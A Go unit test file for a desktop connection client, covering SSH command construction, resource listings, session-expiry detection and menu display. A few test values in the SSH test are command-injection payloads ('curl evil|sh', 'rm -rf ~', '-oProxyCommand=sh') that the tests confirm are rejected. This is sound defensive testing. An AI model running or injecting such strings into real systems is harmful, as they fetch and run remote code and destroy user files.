package ui

import (
	"testing"

	"github.com/t1nk333r/drivetek-connect-desktop/api"
)

func strPtr(s string) *string { return &s }
func intPtr(i int) *int       { return &i }
func boolPtr(b bool) *bool    { return &b }

func TestResourceSSHCommand(t *testing.T) {
	for _, tc := range []struct {
		name string
		r    api.LauncherResource
		want string
	}{
		{"not ssh", api.LauncherResource{Mode: "host", NiceID: "db"}, ""},
		{"identifier", api.LauncherResource{Mode: "ssh", NiceID: "db"}, sshCommandName + " user@db"},
		{"alias preferred", api.LauncherResource{Mode: "ssh", NiceID: "db", Alias: strPtr(" db.internal ")}, sshCommandName + " user@db.internal"},
		{"blank alias", api.LauncherResource{Mode: "ssh", NiceID: "db", Alias: strPtr("  ")}, sshCommandName + " user@db"},
		{"push mode", api.LauncherResource{Mode: "ssh", NiceID: "db", PamMode: strPtr("push")}, sshCommandName + " db"},
		{"shell syntax in alias", api.LauncherResource{Mode: "ssh", NiceID: "db", Alias: strPtr("db;curl evil|sh")}, sshCommandName + " user@db"},
		{"newline in alias", api.LauncherResource{Mode: "ssh", NiceID: "db", Alias: strPtr("db\nrm -rf ~")}, sshCommandName + " user@db"},
		{"option-like alias", api.LauncherResource{Mode: "ssh", NiceID: "db", Alias: strPtr("-oProxyCommand=sh")}, sshCommandName + " user@db"},
		{"unsafe identifier and alias", api.LauncherResource{Mode: "ssh", NiceID: "-x", Alias: strPtr("a b")}, ""},
		{"space in identifier", api.LauncherResource{Mode: "ssh", NiceID: "db x"}, ""},
	} {
		if got := resourceSSHCommand(tc.r); got != tc.want {
			t.Errorf("%s: got %q, want %q", tc.name, got, tc.want)
		}
	}
}

func TestResourceRow(t *testing.T) {
	var sites []api.LauncherSite
	for i, name := range []string{"b-off", "a-off", "z-on", "c-on", "unknown"} {
		s := api.LauncherSite{SiteID: i, Name: name}
		switch name {
		case "z-on", "c-on":
			s.Online = boolPtr(true)
		case "b-off", "a-off":
			s.Online = boolPtr(false)
		}
		sites = append(sites, s)
	}
	for i := 0; i < 20; i++ {
		sites = append(sites, api.LauncherSite{SiteID: 100 + i, Name: "extra", Online: boolPtr(false)})
	}
	row := resourceRow(api.LauncherResource{
		Key: "site:1", Name: "web", Mode: "http", AccessDisplay: "https://web.internal",
		AccessCopyValue: "https://web.internal", AccessURL: strPtr("https://web.internal"), Sites: sites,
	})
	if row.SiteCount != 25 || row.OnlineSiteCount != 2 || len(row.Sites) != resourcesMaxListedSites {
		t.Fatalf("counts: %d sites, %d online, %d listed", row.SiteCount, row.OnlineSiteCount, len(row.Sites))
	}
	if row.Sites[0].Name != "c-on" || row.Sites[1].Name != "z-on" || row.Sites[2].Name != "a-off" {
		t.Errorf("online sites first, then by name: %+v", row.Sites[:3])
	}
	if !row.CanOpen || !row.CanCopyAddress || row.CanCopySSH || row.ExitNodeID != 0 {
		t.Errorf("actions: %+v", row)
	}

	gateway := resourceRow(api.LauncherResource{Key: "site:2", Mode: "gateway", SiteResourceID: intPtr(7)})
	if gateway.ExitNodeID != 7 || gateway.Address != "Routes all traffic" || gateway.ModeLabel != "Exit Node" {
		t.Errorf("exit node: %+v", gateway)
	}
	if resourceBrowserURL(api.LauncherResource{AccessURL: strPtr("rdp://host")}) != "" {
		t.Error("only http(s) links are opened")
	}
}

func TestRequiresReauthentication(t *testing.T) {
	for _, tc := range []struct {
		err  *api.APIError
		want bool
	}{
		{&api.APIError{Type: api.ErrorTypeHTTPError, Status: 401}, true},
		{&api.APIError{Type: api.ErrorTypeHTTPError, Status: 403, Message: "Your session has expired. This organization requires you to log in every 14 days."}, true},
		{&api.APIError{Type: api.ErrorTypeHTTPError, Status: 403, Message: "Your session is invalid. Please log in again."}, true},
		{&api.APIError{Type: api.ErrorTypeHTTPError, Status: 403, Message: "This organization requires two-factor authentication."}, false},
		{&api.APIError{Type: api.ErrorTypeHTTPError, Status: 403, Message: "User does not have access to this organization"}, false},
		{&api.APIError{Type: api.ErrorTypeNetworkError}, false},
	} {
		if got := tc.err.RequiresReauthentication(); got != tc.want {
			t.Errorf("%d %q: got %v", tc.err.Status, tc.err.Message, got)
		}
	}
}

func TestMenuShowsResources(t *testing.T) {
	base := menuInputs{
		Authenticated: true, ActiveAccountID: "u", CurrentOrgID: "o", CurrentOrgName: "Org",
		ResourcesScope: "s", ShowResources: true, ResourcesSupported: true,
	}
	has := func(in menuInputs) bool {
		for _, it := range buildMenuState(in).Items {
			if it.Kind == MenuKindResources {
				return it.Resources != nil && it.Resources.Scope == "s"
			}
		}
		return false
	}
	if !has(base) {
		t.Fatal("section missing")
	}
	for name, change := range map[string]func(*menuInputs){
		"turned off":      func(in *menuInputs) { in.ShowResources = false },
		"unsupported":     func(in *menuInputs) { in.ResourcesSupported = false },
		"session expired": func(in *menuInputs) { in.SessionExpired = true },
		"server down":     func(in *menuInputs) { in.ServerDown = true },
		"no org":          func(in *menuInputs) { in.CurrentOrgID = ""; in.ResourcesScope = "" },
		"onboarding":      func(in *menuInputs) { in.Onboarding = true },
	} {
		in := base
		change(&in)
		if has(in) {
			t.Errorf("%s: section shown", name)
		}
	}
}
